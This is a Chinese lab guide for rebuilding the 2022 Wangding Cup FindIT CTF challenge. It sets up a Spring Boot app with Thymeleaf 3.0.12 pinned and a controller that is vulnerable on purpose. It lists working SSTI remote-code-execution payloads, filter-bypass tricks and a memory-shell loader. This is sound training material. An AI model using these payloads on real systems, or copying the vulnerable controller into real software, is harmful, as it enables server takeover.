# 搭建 [2022 网鼎杯 玄武组] FindIT 题目环境文档

本文档基于提供的文章描述，简化搭建 [2022 网鼎杯 玄武组] FindIT 赛题的本地复现环境。重点保留关键注入点（Thymeleaf SSTI 注入 via 路径参数）和核心依赖（Spring Boot + Thymeleaf 3.0.12）。忽略非核心功能，如完整 Web 应用 UI，只确保 SSTI 漏洞可复现。环境使用 Java 8+ 和 Maven 构建。

## 环境要求
- **JDK**: 8 或更高（推荐 JDK 8 以匹配常见 CTF 环境）
- **Maven**: 3.6+
- **IDE**: IntelliJ IDEA 或 Eclipse（可选，用于调试）
- **操作系统**: Windows/Linux（payload 支持 cmd/sh）

## 核心依赖
使用 Spring Boot Starter，仅保留必要模块。`pom.xml` 配置如下（Thymeleaf 版本固定为 3.0.12，以复现特定修复及绕过）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 http://maven.apache.org/xsd/maven-4.0.0.xsd">
    <modelVersion>4.0.0</modelVersion>

    <groupId>com.example</groupId>
    <artifactId>findit-repro</artifactId>
    <version>1.0-SNAPSHOT</version>

    <parent>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-parent</artifactId>
        <version>2.7.0</version> <!-- 兼容 Thymeleaf 3.0.12 -->
        <relativePath/>
    </parent>

    <dependencies>
        <!-- Spring Boot Web Starter -->
        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-web</artifactId>
        </dependency>
        <!-- Thymeleaf Starter (固定 3.0.12 版本，复现 SSTI 修复及绕过) -->
        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-thymeleaf</artifactId>
            <exclusions>
                <exclusion>
                    <groupId>org.thymeleaf</groupId>
                    <artifactId>thymeleaf-spring5</artifactId>
                </exclusion>
            </exclusions>
        </dependency>
        <dependency>
            <groupId>org.thymeleaf</groupId>
            <artifactId>thymeleaf-spring5</artifactId>
            <version>3.0.12.RELEASE</version>
        </dependency>
    </dependencies>

    <build>
        <plugins>
            <plugin>
                <groupId>org.springframework.boot</groupId>
                <artifactId>spring-boot-maven-plugin</artifactId>
            </plugin>
        </plugins>
    </build>
</project>
```

**说明**:
- Thymeleaf 3.0.12 引入了 SSTI 修复（参考 GitHub issue #809），但存在绕过（如路径双斜杠 `//`、`;/` 和空格/%00 注入）。
- 无需额外依赖（如数据库、安全模块），保持最小化。

## 项目结构
```
findit-repro/
├── pom.xml
├── src/
│   └── main/
│       ├── java/
│       │   └── com/
│       │       └── example/
│       │           ├── FindITApplication.java  # 启动类
│       │           └── controller/
│       │               └── DocController.java  # 注入点 Controller
│       └── resources/
│           ├── application.yml  # 配置（可选）
│           └── templates/       # Thymeleaf 模板（空目录即可）
└── target/  # Maven 构建输出
```

## 关键代码实现

### 1. 启动类 (`FindITApplication.java`)
```java
package com.example;

import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;

@SpringBootApplication
public class FindITApplication {
    public static void main(String[] args) {
        SpringApplication.run(FindITApplication.class, args);
    }
}
```

### 2. 注入点 Controller (`DocController.java`)
这是核心注入点：`/doc/{data}` 路由未使用 `@ResponseBody`，允许 Thymeleaf 模板注入（SSTI）。路径参数 `{data}` 直接渲染为模板名，导致注入。

```java
package com.example.controller;

import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.PathVariable;
import org.springframework.web.bind.annotation.RequestMapping;

@Controller  // 注意：使用 @Controller 而非 @RestController，确保视图解析
public class DocController {

    @RequestMapping("/doc/{data}")
    public String doc(@PathVariable String data) {
        // 无 return 值，默认渲染 templates/{data}.html，但由于无 @ResponseBody，可注入
        return null;  // 允许 Thymeleaf 解析路径为模板名，实现 SSTI
    }
}
```

**注入原理**:
- Thymeleaf 将路径 `{data}` 解析为模板名（如 `/doc//__${payload}__` 绕过视图名检查）。
- 3.0.12 修复禁止 `new` 关键字、T( 前空格等，但可绕过（见 Payload 部分）。
- 服务器启动后，访问 `http://localhost:8080/doc/{payload}` 触发注入。

### 3. 配置 (`application.yml`，可选)
```yaml
server:
  port: 8080
spring:
  thymeleaf:
    cache: false  # 禁用缓存，便于调试
```

## 搭建步骤
1. **创建项目**:
   - 使用 Maven 创建 Spring Boot 项目，或手动复制以上结构。
   - 将 `pom.xml` 置于根目录。

2. **构建与运行**:
   ```bash
   mvn clean install
   mvn spring-boot:run
   ```
   - 服务器启动于 `http://localhost:8080`。

3. **验证环境**:
   - 访问 `http://localhost:8080/doc/test`：应返回 404（无模板），确认 Thymeleaf 解析路径。
   - 检查日志：确认 Thymeleaf 3.0.12 加载。

## 关键注入点测试
使用 curl 或浏览器测试 SSTI。绕过规则：
- 视图名不能与路径一致：用 `//` 或 `;/` 分隔。
- 禁止 `new`、`T(` 空格：用大小写 `nEw`、URL 编码 `%20`、`%00` 绕过。
- 特殊字符（如 `[]`）：URL 编码 `%5B%5D`。

### 示例 Payload（RCE 测试）
- **基本 SpEL 执行**（calc 弹窗，Windows）:
  ```
  http://localhost:8080/doc//__${T(java.lang.Runtime).getRuntime().exec('calc')}__::.x
  ```
  - 绕过：`T (java.lang.Runtime)`（空格绕过 T( 检查）。

- **路径变体**（若 404）:
  ```
  http://localhost:8080/doc;/__${T(java.lang.Runtime).getRuntime().exec('calc')}__::.x
  ```

- **反射绕过（若过滤 Runtime）**:
  ```
  http://localhost:8080/doc//__${''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('calc')}__::.x
  ```

- **回显命令**（whoami）:
  ```
  http://localhost:8080/doc//__${new java.util.Scanner(new java.lang.ProcessBuilder("cmd","/c","whoami").start().getInputStream(),"GBK").useDelimiter("\\A").next()}__::.x
  ```

**预期**:
- 成功：命令执行（calc 弹出或 whoami 输出）。
- 失败（400/404）：调整 URL 编码路径（如 `%2F%2F` 替 `//`）。

## 内存马注入（高级复现）
文章提及内存马（如 Servlet/Filter），但非核心。使用 ReflectUtils defineClass 加载字节码（Base64 编码 EvilFilter/SpringRequestMappingMemshell 类）。

- **示例**（加载 memshell，需预编译字节码为 Base64）:
  ```
  http://localhost:8080/doc//__${T(org.springframework.cglib.core.ReflectUtils).defineClass('memshell',T(org.springframework.util.Base64Utils).decodeFromString('yv66vgAAA...'),T(org.springframework.util.ClassUtils).getDefaultClassLoader())}__::.x
  ```
- 访问 `/shell?cmd=whoami` 测试 RCE。

## 常见问题
- **Tomcat 400/404**: URL 编码特殊字符（如 `/` 为 `%2F`，`[` 为 `%5B`）。
- **无回显**: 使用 Scanner/BufferedReader payload。
- **版本不匹配**: 严格用 Thymeleaf 3.0.12；升级到 3.0.15+ 会完全修复 SSTI。
- **调试**: 添加 `-Dspring.thymeleaf.cache=false` JVM 参数。

此环境最小化复现 FindIT SSTI，仅 ~100 行代码。参考文章：Thymeleaf SSTI 分析及 Bypass、网鼎 CTF FindIT 题解。